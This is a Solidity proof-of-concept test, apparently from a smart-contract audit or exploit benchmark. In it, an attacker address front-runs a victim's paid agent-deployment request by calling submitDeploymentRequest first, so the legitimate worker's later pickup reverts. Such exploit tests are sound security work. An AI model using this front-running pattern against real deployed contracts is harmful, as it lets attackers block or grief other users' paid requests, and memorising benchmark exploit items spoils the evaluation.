// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_542_L06_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant WORKER = address(0x1234);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 proj, string memory prop) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(proj, prop, address(0), "server", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();

        bytes32 projA = keccak256("projA");
        bytes32 reqA = _createRequest(projA, "proposalA");

        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projA, reqA)
        );

        bytes32 projB = keccak256("projB");
        bytes32 reqB = _createRequest(projB, "proposalB");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projB, reqB);

        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projB, reqB)
        );

        assertTrue(okBefore, "before probe should succeed");
        assertFalse(okAfter, "after probe should revert");
    }
}
